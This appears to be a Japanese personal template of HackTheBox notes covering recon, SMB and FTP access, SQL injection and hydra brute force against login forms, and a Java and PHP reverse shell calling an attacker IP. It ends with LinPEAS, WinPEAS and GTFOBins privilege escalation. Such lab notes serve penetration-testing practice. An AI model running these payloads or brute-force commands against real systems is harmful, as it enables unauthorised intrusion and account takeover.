# Machine - Templeto

イントロのマシン

　Step0：

　　ターゲットドメインの確定->paper.htb

　Step1：

　　サブドメインの列挙 -> office.paper, chat.office.paper
　　
　Step2：

　　エンドポイントの抽出

　Step3：

　　パラメータの抽出

　Step4：

　　スキャンの開始
　　
## port scan

#ポート80 は #httpd 

```text
nmap -sV -sC -Pn opensource.htb

PORT     STATE    SERVICE VERSION                                                                             
22/tcp   open     ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux; protocol 2.0)                        
| ssh-hostkey:                                                                                                
|   2048 1e:59:05:7c:a9:58:c9:23:90:0f:75:23:82:3d:05:5f (RSA)                                                
|   256 48:a8:53:e7:e0:08:aa:1d:96:86:52:bb:88:56:a0:b7 (ECDSA)                                               
|_  256 02:1f:97:9e:3c:8e:7a:1c:7c:af:9d:5a:25:4b:b8:c8 (ED25519)         

80/tcp   open     http    Werkzeug/2.1.2 Python/3.10.3                                                        
| fingerprint-strings:                                                                                        
|   GetRequest:                                                                                               
|     HTTP/1.1 200 OK                                                                                         
|     Server: Werkzeug/2.1.2 Python/3.10.3                                                                    
|     Date: Wed, 24 Aug 2022 03:53:06 GMT                                                                     
|     Content-Type: text/html; charset=utf-8                                                                  
|     Content-Length: 5316                                                                                    
|     Connection: close                                                                                       
|     <html lang="en">                                                                                        
|     <head>                                                                                                  
|     <meta charset="UTF-8">                                                                                  
|     <meta name="viewport" content="width=device-width, initial-scale=1.0">
|     <title>upcloud - Upload files for Free!</title>
|     <script src="/static/vendor/jquery/jquery-3.4.1.min.js"></script>
|     <script src="/static/vendor/popper/popper.min.js"></script>
|     <script src="/static/vendor/bootstrap/js/bootstrap.min.js"></script>
|     <script src="/static/js/ie10-viewport-bug-workaround.js"></script>
|     <link rel="stylesheet" href="/static/vendor/bootstrap/css/bootstrap.css"/>
|     <link rel="stylesheet" href=" /static/vendor/bootstrap/css/bootstrap-grid.css"/>
|     <link rel="stylesheet" href=" /static/vendor/bootstrap/css/bootstrap-reboot.css"/>
|     <link rel=
|   HTTPOptions: 
|     HTTP/1.1 200 OK
|     Server: Werkzeug/2.1.2 Python/3.10.3
|     Date: Wed, 24 Aug 2022 03:53:06 GMT
|     Content-Type: text/html; charset=utf-8
|     Allow: HEAD, OPTIONS, GET
|     Content-Length: 0
|     Connection: close
|   RTSPRequest: 
|     <!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 4.01//EN" 
|     "http://www.w3.org/TR/html4/strict.dtd">
|     <html>
|     <head>
|     <meta http-equiv="Content-Type" content="text/html;charset=utf-8">
|     <title>Error response</title>
|     </head>
|     <body>
|     <h1>Error response</h1>
|     <p>Error code: 400</p>
|     <p>Message: Bad request version ('RTSP/1.0').</p> 
|     <p>Error code explanation: HTTPStatus.BAD_REQUEST - Bad request syntax or unsupported method.</p>
|     </body>
|_    </html>
|_http-server-header: Werkzeug/2.1.2 Python/3.10.3
|_http-title: upcloud - Upload files for Free!

3000/tcp filtered ppp
```


## console pin

https://book.hacktricks.xyz/network-services-pentesting/pentesting-web/werkzeug
https://ctftime.org/writeup/17955

__import__('os').popen('whoami').read();

- private_bits
```
┌──(kali㉿kali)-[~]
└─$ cat /sys/class/net/eth0/address
08:00:27:43:73:bc

>>> print(0x0800274373bc)
8796751754172


-----
┌──(kali㉿kali)-[~]
└─$ cat /proc/sys/kernel/random/boot_id
c3476d0d-d6bf-44fc-8ca2-d67dfa9db008

┌──(kali㉿kali)-[~]
└─$ cat /proc/self/cgroup              
0::/user.slice/user-1000.slice/session-7.scope
                                                
```

c3476d0d-d6bf-44fc-8ca2-d67dfa9db008session-7.scope
## Enumulation


```text
┌──(kali㉿kali)-[~/htb/Crocodile]
└─$ gobuster dir -u crocodile.htb -w ~/wordlist/common.txt                                     
```

### サブドメイン探索

サブドメインが無いか探索する。
サブドメインの辞書は[SecList]([https://github.com/danielmiessler/SecLists/blob/master/Discovery/DNS/subdomains-top1million-5000.txt](https://github.com/danielmiessler/SecLists/blob/master/Discovery/DNS/subdomains-top1million-5000.txt))  を使った。
( #SecList  は辞書がたくさん入っているgithubリポジトリで便利)
 
```
$ sudo wfuzz -w subdomains-top1million-110000.txt -c -f wfuzz-output.txt -u "horizontall.htb" -H "HOST:FUZZ.horizontall.htb" --hc 301                                                                                                                    1 ?
 /usr/lib/python3/dist-packages/wfuzz/__init__.py:34: UserWarning:Pycurl is not compiled against Openssl. Wfuzz might not work correctly when fuzzing SSL sites. Check Wfuzz's documentation for more information.
********************************************************
* Wfuzz 3.1.0 - The Web Fuzzer                         *
********************************************************

Target: http://horizontall.htb/
Total requests: 2

====================================================================================================================================================
ID           C.Time       Response   Lines      Word     Chars       Server                           Redirect                         Payload
====================================================================================================================================================

000000001:   0.687s       200        1 L        43 W     901 Ch      nginx/1.14.0 (Ubuntu)                                             "www"
000000002:   0.694s       200        19 L       33 W     413 Ch      nginx/1.14.0 (Ubuntu)                                             "api-prod"

Total time: 0.698018
Processed Requests: 2
Filtered Requests: 0
Requests/sec.: 2.865252
```

## Access

### FTPに繋いでみる。

```text
┌──(kali㉿kali)-[~/htb/Crocodile]
└─$ ftp crocodile.htb                                                         
```

### MySQLに繋いでみる。
```text
$mysql -u root -h 10.129.182.210
```

### RemoteDesctopに繋いでみる。
```text
┌─[htb-meruneru@htb-4ygdk8b8dx]─[~]
└──╼ $xfreerdp /v:10.129.185.113 /cert:ignore /u:Administrator
```

### SMBに繋いでみる。
```text
┌─[htb-meruneru@htb-4ygdk8b8dx]─[~]
└──╼ $smbclient -L 10.129.185.108 
Enter WORKGROUP\htb-meruneru's password: 

	Sharename       Type      Comment
	---------       ----      -------
	ADMIN$          Disk      Remote Admin
	C$              Disk      Default share
	IPC$            IPC       Remote IPC
	WorkShares      Disk     

┌─[✗]─[htb-meruneru@htb-4ygdk8b8dx]─[~]
└──╼ $smbclient  //10.129.185.108/WorkShares
Enter WORKGROUP\htb-meruneru's password: 
Try "help" to get a list of possible commands.
smb: \> 
smb: \> ls
  .                                   D        0  Mon Mar 29 08:22:01 2021
  ..                                  D        0  Mon Mar 29 08:22:01 2021
  Amy.J                               D        0  Mon Mar 29 09:08:24 2021
  James.P                             D        0  Thu Jun  3 08:38:03 2021

smb: \> get Amy.J\worknotes.txt 
getting file \Amy.J\worknotes.txt of size 94 as Amy.J\worknotes.txt (0.3 KiloBytes/sec) (average 0.3 KiloBytes/sec)
smb: \> get James.P\flag.txt 
getting file \James.P\flag.txt of size 32 as James.P\flag.txt (0.1 KiloBytes/sec) (average 0.2 KiloBytes/sec)
smb: \> 

```

### #impacket というpythonライブラリでWindowsにアクセスすることもできることもある。

```text
┌──(kali㉿kali)-[~/tool/impacket]
└─$ psexec.py administrator:@10.129.59.146
                                                       
```

### ブラウザにログインして、ログイン画面でSQL Injectionしてみる。
```text
username: admin '#
password: tekitou
```

### ブラウザにログインして、それっぽいID/PWで試し見る
#hydra で事前に用意したID/Passのそれぞれの組み合わせでログインできないかBruteForceで試す。

```
┌──(kali㉿kali)-[~/htb/markup]
└─$ hydra -L ids.txt -P pass.txt 10.129.95.225 http-post-form "/:username=^USER^&password=^PASS^:Wrong Credentials"
Hydra v9.1 (c) 2020 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2021-11-22 09:05:29
[DATA] max 16 tasks per 1 server, overall 16 tasks, 50 login tries (l:5/p:10), ~4 tries per task
[DATA] attacking http-post-form://10.129.95.225:80/:username=^USER^&password=^PASS^:Wrong Credentials
[80][http-post-form] host: 10.129.95.225   login: admin   password: password
1 of 1 target successfully completed, 1 valid password found
Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2021-11-22 09:05:35

```

```text
admin:admin
guest:guest
user:user
root:root
administrator:password
```

[The top 10 most common passwords list 2021](https://cybernews.com/best-password-managers/most-common-passwords/) を試し見る。
```text
123456
123456789
qwerty
password
12345
qwerty123
1q2w3e
12345678
111111
1234567890
```

### ソフトバージョンをもとに、github等で脆弱性まとめがないか

### mfsconsole関連で攻撃方法がないか調べてみる。

## Foothold
### Reverse shellを試してみる。
ローカルマシン側で #netcat でリッスンさせる。
```text
//ローカルマシン
$ nc -lnvp 8000
```
[Reverse Shell Cheat Sheet](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)  に色々な言語のReverse Shellがあるので、これをサーバ側で実行させる。


```text
String host="10.0.0.1";
int port=8000;
String cmd="/bin/bash";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```


### phpのリバースシェル
#PHP の #Reverseshell は
```/usr/share/webshells/php/php-reverse-shell.php```にあるファイルを使う。

上記ファイルのIP/portを自身のIPと適当なポートにして
アップロードする。

Attacker側でncを使ってリッスンしておいて、下記URLにアクセスして、
リバースシェルを取ることができる。
```http://10.129.41.80/uploads/php-reverse-shell.php```

### 使いやすいシェル

```
python3 -c'import pty;pty.spawn("/bin/bash")'
```

## 管理者権限を取得

### LinPEAS

権限昇格のための情報を収集する #LinPEAS [github](https://github.com/carlospolop/PEASS-ng/tree/master/linPEAS) を実行する。

strapiサーバにはDNSがないので、kaliローカルに置いたファイルをwgetしてもっていく。

```
kali $ wget https://github.com/carlospolop/PEASS-ng/releases/download/refs%2Fpull%2F260%2Fmerge/linpeas.sh

kali $ python3 -m http.server 8000

strapi@horizontall:/tmp$ wget http://10.10.14.3:8000/linpeas.sh
strapi@horizontall:/tmp$ chmod +x linpeas.sh
strapi@horizontall:/tmp$ ./linpeas.sh

```

```
# Output to file
./linpeas.sh -a > /dev/shm/linpeas.txt #Victim
less -r /dev/shm/linpeas.txt #Read with colors
```

### WinPEAS
#WinPEAS というツールをvictim上で実行すると、エスカレーションするための各種情報を表示することができる。
実行結果のうち、赤文字になっている箇所が脆弱性があり、権限昇格できる情報とのこと。

[WinPEASの実行ファイル](https://github.com/carlospolop/PEASS-ng/blob/master/winPEAS/winPEASexe/binaries/x64/Release/winPEASx64.exe)l

[WinPEASの詳細説明](https://book.hacktricks.xyz/windows/windows-local-privilege-escalation)


### viの権限昇格
[viの権限昇格を紹介しているサイト](https://gtfobins.github.io/gtfobins/vi/#sudo)がのっていて、それを実行すると良かった。
[GTFOBins](https://gtfobins.github.io/)というLinuxコマンドの権限バイパスをする手法がまとまっていた。